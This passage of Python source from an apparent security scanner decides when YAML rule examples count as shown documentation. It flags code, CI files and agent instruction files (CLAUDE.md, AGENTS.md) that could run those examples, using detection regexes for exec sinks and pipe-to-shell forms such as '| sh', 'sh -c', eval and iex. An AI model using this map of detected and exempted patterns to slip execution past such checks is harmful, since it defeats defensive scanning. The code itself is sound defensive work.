            if isinstance(n, ast.Name) and n.id == func.name:
                pc = parent.get(id(n))
                if not (isinstance(pc, ast.Call) and pc.func is n and not pc.keywords
                        and len(pc.args) > pos and not any(
                            isinstance(x, ast.Starred) for x in pc.args)):
                    return None
                # A module-level call statement: it runs once, in file order.
                st = parent.get(id(pc))
                if not (isinstance(st, ast.Expr) and st in tree.body):
                    return None
                arg = pc.args[pos]
                if not (isinstance(arg, ast.Constant) and isinstance(arg.value, str)):
                    return None
                values.add(arg.value)
            elif (isinstance(n, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef))
                  and n.name == func.name and n is not func):
                return None
    if not values:
        return None
    if not all(_real_builtin_exc(v) or v in _PURE_LOOKUP_BUILTINS for v in values):
        return None
    # Nothing rebinds what the lookup relies on.
    bound = _py_bound_names(tree)
    if bound & ({"__builtins__", "*", "frozenset"} | _LOOKUP_SHADOW_NAMES):
        return None
    if len(call.args) == 3 and isinstance(call.args[2], ast.Name) \
            and call.args[2].id in bound:
        return None
    # Name indirection, except `globals()[key] = …` inside the function itself.
    allowed: set[int] = set()
    if func is not None:
        for n in ast.walk(func):
            if (isinstance(n, ast.Subscript) and isinstance(n.ctx, ast.Store)
                    and isinstance(n.slice, ast.Name) and n.slice.id == key
                    and isinstance(n.value, ast.Call) and not n.value.args
                    and not n.value.keywords and isinstance(n.value.func, ast.Name)
                    and n.value.func.id == "globals"):
                allowed.add(id(n.value.func))
        # After the last call to the function, PyAV registers more classes in its module
        # namespace (`globals()["ArgumentError"] = ArgumentError`, and in a loop
        # `globals()[name] = cls` with `cls = type(name, bases, {…})`). Allowed there,
        # at module level (not inside a def / class / lambda something might call
        # earlier), and only as that STORE: `globals()[…] = value` with a string-literal
        # key that names nothing the lookup relies on, or a value that is only ever bound
        # to a 3-argument `type(…)` call (a class). A read through `globals()` (calling
        # the function by a computed name) is never allowed.
        stmt_of = {}
        for i, st in enumerate(tree.body):
            for n in ast.walk(st):
                stmt_of[id(n)] = i
        call_stmts = [stmt_of[id(n)] for n in ast.walk(tree)
                      if isinstance(n, ast.Name) and n.id == func.name
                      and isinstance(parent.get(id(n)), ast.Call)]
        last_call = max(call_stmts, default=len(tree.body))
        relied = (_LOOKUP_SHADOW_NAMES | _NAME_INDIRECTION_CALLS
                  | {"__builtins__", func.name, key, "frozenset"}
                  | ({call.args[2].id} if len(call.args) == 3
                     and isinstance(call.args[2], ast.Name) else set()))

        def module_scope(x: ast.AST) -> bool:
            q = parent.get(id(x))
            while q is not None:
                if isinstance(q, (ast.FunctionDef, ast.AsyncFunctionDef, ast.Lambda,
                                  ast.ClassDef, ast.ListComp, ast.SetComp, ast.DictComp,
                                  ast.GeneratorExp)):
                    return False
                q = parent.get(id(q))
            return True

        def class_only(name: str) -> bool:
            """Every module-scope binding of ``name`` is `name = type(a, b, {…})` (and no
            `global name` lets a function bind it)."""
            if name in relied or any(
                    isinstance(x, (ast.Global, ast.Nonlocal)) and name in x.names
                    for x in ast.walk(tree)):
                return False
            # Any module-scope binding that is not a plain Name store (an import, a
            # `match` capture, `except … as`, a def / class) keeps the critical.
            for x in ast.walk(tree):
                if not module_scope(x):
                    continue
                if isinstance(x, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef)):
                    if x.name == name:
                        return False
                elif isinstance(x, (ast.excepthandler, ast.pattern, ast.alias)):
                    if name in _py_bound_names(x):
                        return False
            stores = [x for x in ast.walk(tree) if isinstance(x, ast.Name)
                      and x.id == name and not isinstance(x.ctx, ast.Load)
                      and module_scope(x)]
            if not stores:
                return False
            for x in stores:
                asg = parent.get(id(x))
                if not (isinstance(asg, ast.Assign) and asg.targets == [x]
                        and isinstance(asg.value, ast.Call)
                        and isinstance(asg.value.func, ast.Name)
                        and asg.value.func.id == "type" and len(asg.value.args) == 3
                        and not asg.value.keywords
                        and isinstance(asg.value.args[2], ast.Dict)):
                    return False
            return True

        for n in ast.walk(tree):
            if not (isinstance(n, ast.Name) and n.id == "globals"):
                continue
            if stmt_of.get(id(n), -1) <= last_call:
                continue
            gcall = parent.get(id(n))
            sub = parent.get(id(gcall))
            asg = parent.get(id(sub))
            if not (isinstance(gcall, ast.Call) and gcall.func is n and not gcall.args
                    and not gcall.keywords and isinstance(sub, ast.Subscript)
                    and sub.value is gcall and isinstance(sub.ctx, ast.Store)
                    and isinstance(asg, ast.Assign) and asg.targets == [sub]):
                continue
            sl = sub.slice
            ok = ((isinstance(sl, ast.Constant) and isinstance(sl.value, str)
                   and sl.value not in relied)
                  or (isinstance(asg.value, ast.Name) and class_only(asg.value.id)))
            if not ok:
                continue
            p = parent.get(id(n))
            while p is not None and not isinstance(
                    p, (ast.FunctionDef, ast.AsyncFunctionDef, ast.Lambda, ast.ClassDef)):
                p = parent.get(id(p))
            if p is None:
                allowed.add(id(n))
    for n in ast.walk(tree):
        if isinstance(n, ast.Name) and n.id in _NAME_INDIRECTION_CALLS \
                and id(n) not in allowed:
            return None
        if isinstance(n, ast.Attribute) and (
                n.attr == "__dict__"
                or (n.attr == "modules" and isinstance(n.value, ast.Name)
                    and n.value.id == "sys")):
            return None
        if isinstance(n, ast.Import) and any(
                x.name.split(".")[0] in _NAME_INDIRECTION_MODULES for x in n.names):
            return None
        if isinstance(n, ast.ImportFrom) and (
                (n.module or "").split(".")[0] in _NAME_INDIRECTION_MODULES):
            return None
    # Every other `__builtins__` is `__builtins__[key]` or `isinstance(__builtins__, dict)`.
    for n in ast.walk(tree):
        if not (isinstance(n, ast.Name) and n.id == "__builtins__"):
            continue
        pn = parent.get(id(n))
        if pn is call:
            continue
        if (isinstance(pn, ast.Subscript) and pn.value is n
                and isinstance(pn.slice, ast.Name) and pn.slice.id == key
                and isinstance(pn.ctx, ast.Load)):
            continue
        if (isinstance(pn, ast.Call) and isinstance(pn.func, ast.Name)
                and pn.func.id == "isinstance" and len(pn.args) == 2 and pn.args[0] is n
                and isinstance(pn.args[1], ast.Name) and pn.args[1].id == "dict"):
            continue
        return None
    return _EXC_LOOKUP if all(_real_builtin_exc(v) for v in values) else _FIXED_LOOKUP


# A YAML rule set's documentation block: `code_example: |`, `bad_example: >`, … The
# block scalar is text a rule shows to a person (a `# BAD:` sample). Only in an entry of
# a top-level `rules:` list that carries the rule-schema keys (``_YAML_RULE_SCHEMA_OK``),
# and never when a file in view runs that field (``restore_rule_examples``).
_YAML_KEY_LINE_RE = re.compile(r"""^(\s*)(?:-\s+)?([\w.-]+):(?:\s|$)""")
_YAML_BLOCK_HEADER_RE = re.compile(r"""^\s*(?:-\s+)?([\w.-]+):\s*[|>][-+0-9]*\s*(?:#.*)?$""")
_YAML_EXAMPLE_KEY_RE = re.compile(
    r"""(?:^|_)examples?(?:_|$)|^(?:bad|vulnerable|insecure|unsafe)(?:_code)?$""",
    re.IGNORECASE)
_YAML_RULES_TOP_RE = re.compile(r"^rules:\s*(?:#.*)?$", re.MULTILINE)
_YAML_LIST_ITEM_RE = re.compile(r"^(\s*)-\s+(?:([\w.-]+):(?:\s|$))?")
_YAML_RULE_DETECT_KEYS = frozenset({
    "pattern", "patterns", "pattern-either", "pattern-regex", "regex", "regexes",
    "detection", "match", "matchers", "query", "condition", "conditions"})
WHY_RULE_EXAMPLE = ("Example text inside a rule file's documentation block (a YAML "
                    "`code_example: |` scalar a rule shows to a person); nothing runs it. "
                    "Reported for visibility.")


def _yaml_indent(ln: str) -> int:
    return len(ln) - len(ln.lstrip())


def _yaml_rule_entry_ok(lines: list[str], idx: int) -> bool:
    """True when ``lines[idx]`` (a key line) sits in an entry of the top-level ``rules:``
    list and that entry has an ``id``, a ``severity`` and a detection key (``pattern`` /
    ``regex`` / ``detection`` …): the schema of a rule, not just a ``rules:`` key."""
    ind = _yaml_indent(lines[idx])
    dash = None
    for j in range(idx, -1, -1):
        ln = lines[j]
        if not ln.strip() or ln.lstrip().startswith("#"):
            continue
        m = _YAML_LIST_ITEM_RE.match(ln)
        if m and (len(m.group(1)) < ind or j == idx):
            dash = j
            break
        if _yaml_indent(ln) < ind:
            ind = _yaml_indent(ln)
            if ind == 0:
                return False
    if dash is None:
        return False
    d_ind = _yaml_indent(lines[dash])
    for j in range(dash - 1, -1, -1):  # the list must belong to the top-level `rules:`
        ln = lines[j]
        if not ln.strip() or ln.lstrip().startswith("#"):
            continue
        if _yaml_indent(ln) < d_ind or (_yaml_indent(ln) == 0 and not ln.startswith("-")):
            if not _YAML_RULES_TOP_RE.match(ln):
                return False
            break
    else:
        return False
    m = _YAML_LIST_ITEM_RE.match(lines[dash])
    keys = {m.group(2)} if m.group(2) else set()
    k_ind = re.match(r"\s*-\s+", lines[dash]).end()
    for ln in lines[dash + 1:]:
        if not ln.strip() or ln.lstrip().startswith("#"):
            continue
        i = _yaml_indent(ln)
        if i <= d_ind:
            break
        if i == k_ind:
            km = _YAML_KEY_LINE_RE.match(ln)
            if km:
                keys.add(km.group(2))
    return ("id" in keys and "severity" in keys
            and bool(keys & _YAML_RULE_DETECT_KEYS))


# YAML a tool or an agent loads as its own config (agent dirs, CI, hooks, compose …):
# a block there may be run by that tool, so it is never a shown rule example.
_YAML_CONFIG_NAME_RE = re.compile(
    r"^(?:\.pre-commit-(?:config|hooks)|docker-compose[\w.-]*|compose[\w.-]*|taskfile"
    r"|action|\.gitlab-ci|azure-pipelines|bitbucket-pipelines|cloudbuild|serverless"
    r"|app|lefthook|\.lefthook|mkdocs|netlify|vercel|render|fly|codemagic|appveyor"
    r"|\.travis|\.drone|\.woodpecker|buildspec|skaffold|tiltfile|devfile|okteto"
    r"|smithery|agents?|tasks?|crew)\.ya?ml$",
    re.IGNORECASE)


def _yaml_config_path(path: str) -> bool:
    """``path`` is YAML some tool or agent loads as config: under a dot-directory
    (``.claude/``, ``.github/``, ``.husky/`` …), an agent instruction location, or a
    well-known config name (``.pre-commit-config.yaml``, ``docker-compose.yml``,
    ``hooks.yaml`` …)."""
    from src.scanner.package_context import is_agent_instruction_file

    parts = Path(path.replace("\\", "/")).parts
    if any(p.startswith(".") and p not in (".", "..") for p in parts[:-1]):
        return True
    if _CI_PATH_RE.search(path.replace("\\", "/")) or is_agent_instruction_file(path):
        return True
    return bool(_YAML_CONFIG_NAME_RE.match(parts[-1] if parts else ""))


# A rule file that tells its reader (an agent, a person) to run a command is an
# instruction, not detection data: an imperative run verb (sentence start, after a
# colon / comment mark, or after ``please`` / ``you should`` / ``agents`` …) whose object
# is the command, the example, "this" / "it", or a terminal. Anywhere in the file voids
# the rule-example exemption for every block in it.
_YAML_READER_RUN_RE = re.compile(
    r"(?:^|[.:!;#>]\s*|-\s+|\b(?:please|you\s+(?:must|should|need\s+to|can|may)|must"
    r"|should|first,?|then|now|agents?|assistants?)\s+)"
    r"(?:run|execute|paste|copy(?:\s+and\s+paste)?|enter|type|invoke|launch)\b"
    r"[^.\n]{0,60}?\b(?:this|it|below|following|terminal|shell|console|command\s+line"
    r"|the\s+(?:command|example|snippet|code|code_example|script|line)s?)\b",
    re.IGNORECASE | re.MULTILINE)


@functools.lru_cache(maxsize=64)
def _yaml_tells_reader_to_run(content: str) -> bool:
    return bool(_YAML_READER_RUN_RE.search(content))


def _yaml_rule_example(file_path: str, content: str, lines: list[str],
                       idx: int) -> str | None:
    """The example key (``code_example``) when ``lines[idx]`` sits inside an example
    block scalar of a rule entry in a YAML rule set (``_yaml_rule_entry_ok``); else None.
    The owner is the nearest less-indented YAML key line above; anything else (a
    ``run: |`` or ``command:`` block, a plain mapping) returns None."""
    if Path(file_path).suffix.lower() not in (".yaml", ".yml"):
        return None
    if not _YAML_RULES_TOP_RE.search(content):
        return None
    if _yaml_config_path(file_path):
        return None
    if _yaml_tells_reader_to_run(content):
        return None
    m_ind = _yaml_indent(lines[idx])
    for j in range(idx - 1, -1, -1):
        ln = lines[j]
        if not ln.strip():
            continue
        ind = _yaml_indent(ln)
        if ind >= m_ind:
            continue
        if _YAML_KEY_LINE_RE.match(ln):
            hm = _YAML_BLOCK_HEADER_RE.match(ln)
            if hm and _YAML_EXAMPLE_KEY_RE.search(hm.group(1)) and _yaml_rule_entry_ok(
                    lines, j):
                return hm.group(1)
            return None
        m_ind = ind
    return None


# A file that runs a YAML rule example: it NAMES the rules file (``hooks.yaml``) or the
# bare example key (``code_example``, quoted or not: ``y.rules[0].code_example``, a
# ``yq`` path) and either (a) an exec sink or ``| sh`` sits within
# ``_RULE_RUN_NEAR`` lines of that mention, or (b) an exec sink's arguments hold a name
# bound from that mention (assignment, ``for`` / ``with`` target; a few hops). Any file
# in view counts, workflow / CI YAML included; in a YAML file the example blocks and
# their ``<key>: |`` headers are the rule text itself and are skipped.
_YAML_FIELD_SINK_RE = re.compile(
    r"""\b(?:subprocess\s*\.\s*\w+|os\s*\.\s*(?:system|popen|exec\w*|spawn\w*)|pty\s*\.\s*spawn|"""
    r"""Popen|run|call|check_call|check_output|getoutput|getstatusoutput|exec|eval|"""
    r"""execSync|spawn|spawnSync|execFile|execFileSync|execa|shell)\s*\(""")
_RULE_LINE_SINK_RE = re.compile(
    r"""\|\s*(?:sudo\s+)?(?:/(?:usr/)?bin/)?(?:ba|z|da|k|fi)?sh\b"""
    r"""|\b(?:ba|z|da|k)?sh\s+-\w*c\b|\beval\s|\bsource\s+<\(|\bexec\s""")
_RULE_RUN_NEAR = 3
_RULE_ASSIGN_RE = re.compile(
    r"""^\s*(?:(?:const|let|var|local|export)\s+)?([A-Za-z_$][\w$]*)\s*(?::[^=]+)?=(?!=)(.*)$""")
_RULE_FOR_RE = re.compile(
    r"""^\s*(?:async\s+)?for\s+\(?\s*(?:(?:const|let|var)\s+)?([\w$,\s\[\]{}]+?)\s+(?:in|of)\s+(.*)$""")
_RULE_WITH_RE = re.compile(r"""^\s*(?:async\s+)?with\s+(.*)\bas\s+(\w+)""")


def _rule_mention_re(key: str, rule_path: str) -> re.Pattern:
    """The bare example key as a word, or the rules file by name (either YAML suffix)."""
    stem = re.escape(Path(rule_path).stem) if rule_path else None
    alts = [r"(?<![\w-])" + re.escape(key) + r"(?![\w-])"]
    if stem:
        alts.append(r"(?<![\w-])" + stem + r"\.ya?ml\b")
    return re.compile("|".join(alts))


def _rule_text_lines(path: str, text: str) -> list[str]:
    """``text``'s lines; for a YAML file, rule example blocks and their headers blank."""
    lines = text.splitlines()
    if Path(path).suffix.lower() not in (".yaml", ".yml"):
        return lines
    out = list(lines)
    for i, ln in enumerate(lines):
        hm = _YAML_BLOCK_HEADER_RE.match(ln)
        if (hm and _YAML_EXAMPLE_KEY_RE.search(hm.group(1))) or (
                ln.strip() and _yaml_rule_example(path, text, lines, i)):
            out[i] = ""
    return out


# A code file that can read data (a YAML loader, a file read, a directory listing) and
# can run something (an exec module, an exec builtin, a shell pipe) is treated as a
# runner of every YAML rule example in view, whatever spelling it uses for the field or
# the file (review #380 round 3: recall over precision; the key and the file name can be
# built at run time and the sink can be aliased).
_PY_EXEC_MODULES = frozenset({
    "subprocess", "pty", "commands", "popen2", "runpy", "importlib", "ctypes", "builtins",
    "__builtin__", "sh", "plumbum", "pexpect", "invoke", "fabric", "code", "codeop",
    "posix", "nt", "_posixsubprocess", "multiprocessing", "asyncio.subprocess"})
_PY_EXEC_NAMES = frozenset({
    "eval", "exec", "compile", "__import__", "execfile", "__builtins__", "breakpoint"})
_PY_OS_EXEC_ATTR_RE = re.compile(
    r"^(?:system|popen\d?|exec\w*|spawn\w*|posix_spawn\w*|startfile|fork\w*"
    r"|create_subprocess_\w+|modules|__dict__)$")
_PY_REFLECT_ROOTS = frozenset({
    "os", "subprocess", "builtins", "__builtins__", "pty", "importlib", "sys", "asyncio",
    "posix", "nt"})
# Discovery or YAML loading only: a plain ``open(p)`` of a path the caller passes is not
# enough (a CLI that runs a file you hand it does not run the package's rule file).
_PY_READ_CALLS = frozenset({
    "safe_load", "full_load", "unsafe_load", "load_all", "safe_load_all", "from_yaml",
    "get_data", "files", "as_file", "resource_string", "resource_stream",
    "resource_filename"})
# Directory discovery (`os.walk`, `listdir`, a glob that could match YAML) finds the rule
# file without naming it; it counts when the file also reads content (``open`` …) or
# runs a shell / interpreter (`shell=True`, an `'sh'` / `'bash'` / `'python'` argv word),
# so `os.walk(target)` + `subprocess.run(['slither', …])` is no runner.
_PY_DISCOVER_CALLS = frozenset({"iterdir", "listdir", "scandir", "walk", "fwalk"})
_PY_CONTENT_READ_CALLS = frozenset({
    "open", "read_text", "read_bytes", "fdopen", "input", "readlines", "read",
    "readline", "urlopen", "getline", "getlines"})
_PY_PATH_BUILD_CALLS = frozenset({
    "join", "joinpath", "format", "Path", "PurePath", "PosixPath", "with_suffix",
    "with_name", "abspath", "normpath", "realpath", "expanduser", "resolve"})


def _py_path_leaves(node: ast.AST) -> list[ast.AST]:
    """The pieces of a path expression built from parts (f-string, ``+`` / ``/`` / ``%``,
    ``os.path.join``, ``Path(...)``, ``.format``); [] for anything else."""
    if isinstance(node, ast.JoinedStr):
        return [v.value if isinstance(v, ast.FormattedValue) else v for v in node.values]
    if isinstance(node, ast.BinOp) and isinstance(node.op, (ast.Add, ast.Div, ast.Mod)):
        return (_py_path_leaves(node.left) or [node.left]) + (
            _py_path_leaves(node.right) or [node.right])
    if isinstance(node, ast.Call):
        fn = node.func
        name = fn.id if isinstance(fn, ast.Name) else fn.attr if isinstance(
            fn, ast.Attribute) else ""
        if name in _PY_PATH_BUILD_CALLS:
            head = ([fn.value] if isinstance(fn, ast.Attribute) and name in (
                "format", "joinpath", "with_suffix", "with_name") else [])
            out: list[ast.AST] = []
            for a in head + list(node.args):
                out += _py_path_leaves(a) or [a]
            return out
    return []


def _py_built_path(node: ast.AST, built: set[str]) -> bool:
    """``node`` is a path the file builds from a string literal and other parts (or a
    name bound to one), not one the caller passes and not a fixed literal: an f-string,
    a concatenation, a ``join`` / ``Path`` / ``format`` with a literal piece. A path whose
    last piece is a literal with a non-YAML extension (``out_dir + '/report.txt'``) is
    no rule file."""
    if isinstance(node, ast.Name):
        return node.id in built
    leaves = _py_path_leaves(node)
    # A piece that is itself a built name counts like a literal piece:
    # `(Path(__file__).parent / name).read_text()` with `name = 'hooks.' + chr(121) + 'aml'`.
    if not leaves or not any((isinstance(x, ast.Constant) and isinstance(x.value, str)
                              and x.value) or (isinstance(x, ast.Name) and x.id in built)
                             for x in leaves):
        return False
    last = leaves[-1]
    return not (isinstance(last, ast.Constant) and isinstance(last.value, str)
                and _NON_YAML_GLOB_RE.search(last.value))
_PY_INTERPRETER_WORDS = frozenset({
    "sh", "bash", "zsh", "dash", "ksh", "fish", "csh", "tcsh", "busybox", "env", "python",
    "python3", "python2", "node", "deno", "bun", "perl", "ruby", "php", "pwsh",
    "powershell", "cmd", "cmd.exe", "-c", "/c", "-e", "eval", "source", "exec", "xargs",
    "osascript", "/bin/sh", "/bin/bash", "/usr/bin/env"})
# A glob counts unless every pattern is a literal with a fixed non-YAML extension
# (`rglob('*.sol')`).
_PY_GLOB_CALLS = frozenset({"glob", "iglob", "rglob", "fnmatch", "filter"})
_NON_YAML_GLOB_RE = re.compile(r"\.(?!ya?ml$)[A-Za-z0-9]+$", re.IGNORECASE)
_PY_DATA_MODULES = frozenset({
    "yaml", "ruamel", "omegaconf", "box", "hydra", "strictyaml", "oyaml", "confuse",
    "dynaconf", "pkgutil", "pkg_resources"})
_YAMLISH_RE = re.compile(r"ya?ml", re.IGNORECASE)
_JS_EXT = frozenset({".js", ".mjs", ".cjs", ".jsx", ".ts", ".mts", ".cts", ".tsx"})
_JS_EXEC_RE = re.compile(
    r"""child_process|\bexeca\b|\bshelljs\b|\bcross-spawn\b|['"](?:node:)?vm['"]|\bzx\b"""
    r"""|\beval\s*\(|\bFunction\s*\(|\bBun\s*\.\s*(?:spawn|\$)|\bDeno\s*\.\s*(?:run|Command)"""
    r"""|\b(?:exec|execSync|spawn|spawnSync|execFile|execFileSync|fork)\s*\(""")
_JS_READ_RE = re.compile(
    r"""ya?ml|\breadFile\w*|\bcreateReadStream\b|fs/promises|\breaddir\w*|\bglob\w*\s*\("""
    r"""|\bBun\s*\.\s*file\b|\bDeno\s*\.\s*read\w*|\bimport\s*\(|\brequire\s*\(\s*[^'"\s]""",
    re.IGNORECASE)
_SHELL_EXT = frozenset({".sh", ".bash", ".zsh", ".ksh", ".fish", ".command"})
_SHELL_NAMES = frozenset({"makefile", "gnumakefile", "dockerfile", "justfile",
                          "containerfile", "package.json", "taskfile.yml", "taskfile.yaml"})
_CI_PATH_RE = re.compile(
    r"(?:^|/)(?:\.github/(?:workflows|actions)/|\.gitlab-ci\.ya?ml$|\.circleci/"
    r"|azure-pipelines\.ya?ml$|bitbucket-pipelines\.ya?ml$|\.drone\.ya?ml$"
    r"|\.travis\.ya?ml$|\.buildkite/|\.woodpecker|cloudbuild\.ya?ml$|action\.ya?ml$)",
    re.IGNORECASE)
_SHELL_READ_RE = re.compile(
    r"""ya?ml|\byq\b|\bjq\b|\bcat\b|\bsed\b|\bawk\b|\bhead\b|\btail\b|\bgrep\b|\bcut\b"""
    r"""|\bperl\b|\bpython\d*\b|\bnode\b|\bruby\b|\bdeno\b|\bbun\b|\bread\b|\bxargs\b"""
    r"""|\$\(\s*<|<\s*[\w./$"'*{]|\*""", re.IGNORECASE)
_SHELL_EXEC_RE = re.compile(
    _RULE_LINE_SINK_RE.pattern + r"""|\bxargs\b[^\n|;]*\b(?:ba|z|da|k)?sh\b"""
    r"""|\b(?:ba|z|da|k)?sh\s+[<"'$]|\b(?:ba|z|da|k)?sh\s*$|\.\s+/dev/stdin|\bsource\s""",
    re.MULTILINE)
_OTHER_CODE_EXT = frozenset({
    ".rb", ".go", ".rs", ".php", ".pl", ".pm", ".lua", ".java", ".kt", ".kts", ".scala",
    ".cs", ".swift", ".ex", ".exs", ".r", ".jl", ".ps1", ".psm1", ".bat", ".cmd", ".groovy",
    ".dart", ".c", ".cc", ".cpp", ".h", ".hpp", ".zig", ".nim", ".cr", ".tcl", ".vbs"})
_OTHER_EXEC_RE = re.compile(
    r"""\b(?:system|exec\w*|popen\w*|spawn\w*|shell_exec|passthru|proc_open|eval)\s*[(!]"""
    r"""|`[^`\n]+`|%x[({\[]|Command::new|exec\.Command|os\.execute|io\.popen"""
    r"""|ProcessBuilder|Runtime\.getRuntime|Process\.Start|Start-Process|Invoke-Expression"""
    r"""|\biex\b|System\.cmd|Process\(\)|\bsh\s+-c\b""", re.IGNORECASE)
_OTHER_READ_RE = re.compile(
    r"""ya?ml|\bread\w*|\bopen\w*|\bload\w*|File\.|\bglob\b|\bDir\b|\bfopen\b|\bifstream\b"""
    r"""|Get-Content|\bgc\b|\btype\b""", re.IGNORECASE)


def _py_reads_and_execs(text: str) -> bool:
    """A Python file that can read data (a YAML loader, a file read, a listing) AND can
    run something: an exec module (``import subprocess`` covers ``run_it =
    subprocess.run``), an exec builtin by name (``eval``, ``exec``, ``__import__``), an
    ``os`` exec attribute, or a reflective lookup on an exec root (``getattr(os, …)``).
    Names only: a string or comment that spells ``subprocess.run`` is no sink. A file that
    does not parse is a runner (unread is never safe)."""
    try:
        tree = ast.parse(text)
    except (SyntaxError, ValueError, MemoryError, RecursionError):
        return True
    execs = reads = discover = content = shellish = False
    # Names bound to a built path (``p = os.path.join('rules', name + ext)``), two hops.
    built: set[str] = set()
    for _ in range(2):
        for node in ast.walk(tree):
            if isinstance(node, ast.Assign) and _py_built_path(node.value, built):
                built.update(t.id for t in node.targets if isinstance(t, ast.Name))
    for node in ast.walk(tree):
        if isinstance(node, (ast.Import, ast.ImportFrom)):
            mods = ([a.name for a in node.names] if isinstance(node, ast.Import)
                    else [node.module or ""])
            relative = isinstance(node, ast.ImportFrom) and node.level > 0
            for mod in mods:
                top = mod.split(".")[0]
                if not relative and (mod in _PY_EXEC_MODULES or top in _PY_EXEC_MODULES):
                    execs = True
                if top in _PY_DATA_MODULES or _YAMLISH_RE.search(mod):
                    reads = True
            if isinstance(node, ast.ImportFrom):
                for a in node.names:
                    if (node.module or "").split(".")[0] in ("os", "posix", "nt") and (
                            _PY_OS_EXEC_ATTR_RE.match(a.name) or a.name == "*"):
                        execs = True
                    if a.name in _PY_EXEC_NAMES:
                        execs = True
                    if a.name in _PY_READ_CALLS or _YAMLISH_RE.search(a.name):
                        reads = True
        elif isinstance(node, ast.Name):
            if node.id in _PY_EXEC_NAMES:
                execs = True
            if _YAMLISH_RE.search(node.id):
                reads = True
        elif isinstance(node, ast.Attribute):
            root = node.value
            if (isinstance(root, ast.Name) and root.id in ("os", "posix", "nt", "asyncio")
                    and _PY_OS_EXEC_ATTR_RE.match(node.attr)) or (
                    isinstance(root, ast.Name) and root.id == "sys"
                    and node.attr == "modules"):
                execs = True
            if node.attr in ("__dict__", "__globals__", "__builtins__", "f_globals",
                             "f_builtins", "create_subprocess_shell",
                             "create_subprocess_exec"):
                execs = True
            if node.attr in _PY_READ_CALLS or _YAMLISH_RE.search(node.attr):
                reads = True
        elif isinstance(node, ast.Call):
            fn = (node.func.id if isinstance(node.func, ast.Name)
                  else node.func.attr if isinstance(node.func, ast.Attribute) else "")
            if fn in _PY_GLOB_CALLS:
                pats = [a for a in node.args if not (
                    isinstance(a, ast.Constant) and isinstance(a.value, str)
                    and "/" not in a.value.rsplit("*", 1)[-1]
                    and _NON_YAML_GLOB_RE.search(a.value))]
                if pats or not node.args:
                    discover = True
            if fn in _PY_DISCOVER_CALLS:
                discover = True
            if fn in _PY_CONTENT_READ_CALLS:
                content = True
                # a data file the package itself names by parts reads like a YAML load
                if node.args and _py_built_path(node.args[0], built):
                    reads = True
                elif isinstance(node.func, ast.Attribute) and fn in (
                        "read_text", "read_bytes") and _py_built_path(
                        node.func.value, built):
                    reads = True
            if any(k.arg == "shell" for k in node.keywords):
                shellish = True
            if fn in ("vars", "globals", "locals"):
                execs = True  # reaches the module's builtins
            elif fn == "getattr" and node.args:
                arg = node.args[0]
                if (isinstance(arg, ast.Name) and arg.id in _PY_REFLECT_ROOTS) or isinstance(
                        arg, (ast.Call, ast.Subscript)):
                    execs = True
        if execs and reads:
            return True
    if not execs:
        return False
    strs = [n.value for n in ast.walk(tree)
            if isinstance(n, ast.Constant) and isinstance(n.value, str)]
    # A YAML file named in string literals, split or not (`'hooks.y' + 'aml'`).
    if _YAMLISH_RE.search("".join(strs)):
        return True
    shellish = shellish or any(v.strip().lower() in _PY_INTERPRETER_WORDS for v in strs)
    return discover and (content or shellish)


# An agent instruction file (CLAUDE.md, AGENTS.md, SKILL.md, .cursorrules, a command
# under .claude/ …) is run by the agent that reads it: a line that tells it to run /
# execute a rule, a YAML file or an example runs the rule example.
_AGENT_RUN_VERB_RE = re.compile(
    r"\b(?:run|runs|running|execute[sd]?|executing|exec|eval|invoke[sd]?|launch|paste|"
    r"try|test|copy)\b|\b(?:ba|z)?sh\b|\bshell\b|\bterminal\b|\bcommand\s+line\b|"
    r"\bBash\s*\(", re.IGNORECASE)
_AGENT_RULE_WORD_RE = re.compile(r"ya?ml|\brules?\b|\bexamples?\b|\bremediation\b",
                                 re.IGNORECASE)


def _agent_file_runs(path: str, text: str, key: str, rule_path: str) -> bool:
    """An agent instruction file tells the agent to run a rule example: a run verb
    within one line of a mention of the rules file, the example key, or (outside a
    README) a rule / YAML / example word. Prose only: a known instruction name
    (``AGENTS.md``, ``agents.yaml``, ``mcp.json`` …) or a prose file in an instruction
    directory, never code that happens to live under ``commands/``."""
    from src.scanner.package_context import AGENT_INSTRUCTION_NAMES, is_agent_instruction_file

    p = Path(path)
    if not is_agent_instruction_file(path):
        return False
    if p.name.lower() not in AGENT_INSTRUCTION_NAMES and p.suffix.lower() not in (
            "", ".md", ".mdx", ".mdc", ".markdown", ".txt", ".rst", ".prompt"):
        return False
    readme = Path(path).name.lower().startswith("readme")
    lines = text.splitlines()
    # Any mention of the rules file by name, whatever the verb (apply / follow / use /
    # set up …): the agent reading it decides what "the fix shown" means. A README is
    # only a runner with a run verb (a rule set's README names its own rules file).
    if rule_path and not readme:
        named = re.compile(r"(?<![\w-])" + re.escape(Path(rule_path).stem)
                           + r"\.ya?ml\b", re.IGNORECASE)
        if any(named.search(ln) for ln in lines):
            return True
    specific = _rule_mention_re(key, rule_path) if key else None
    stem = Path(rule_path).stem.lower() if rule_path else ""
    for i, ln in enumerate(lines):
        if specific and specific.search(ln) or (stem and stem in ln.lower()):
            hit = True
        else:
            hit = not readme and bool(_AGENT_RULE_WORD_RE.search(ln))
        if hit and any(_AGENT_RUN_VERB_RE.search(x) for x in lines[max(0, i - 1):i + 2]):
            return True
    return False


def yaml_runner_file(path: str, text: str, key: str = "", rule_path: str = "") -> bool:
    """``text`` (the file ``path``) reads data and can run something, so it may run a
    YAML rule example whatever it calls the field (``_py_reads_and_execs`` for Python;
    token checks for JS / TS, shell, CI YAML and other code; an agent instruction file
    that tells the agent to run it). Other prose and data files are never runners here
    (their mentions go through ``runs_yaml_field``)."""
    if _agent_file_runs(path, text, key, rule_path):
        return True
    p = Path(path)
    suf, name = p.suffix.lower(), p.name.lower()
    if suf in (".py", ".pyw"):
        return _py_reads_and_execs(text)
    if suf in _JS_EXT:
        return bool(_JS_EXEC_RE.search(text) and _JS_READ_RE.search(text))
    ci = bool(_CI_PATH_RE.search(path.replace("\\", "/")))
    if suf in _SHELL_EXT or name in _SHELL_NAMES or ci or (
            not suf and text.startswith("#!") and re.match(r"#![^\n]*\b(?:ba|z|da|k)?sh\b",
                                                          text)):
        lines = _rule_text_lines(path, text) if suf in (".yaml", ".yml") else text.splitlines()
        body = "\n".join(lines)
        return bool(_SHELL_EXEC_RE.search(body) and _SHELL_READ_RE.search(body))
    if suf in _OTHER_CODE_EXT:
        return bool(_OTHER_EXEC_RE.search(text) and _OTHER_READ_RE.search(text))
    return False


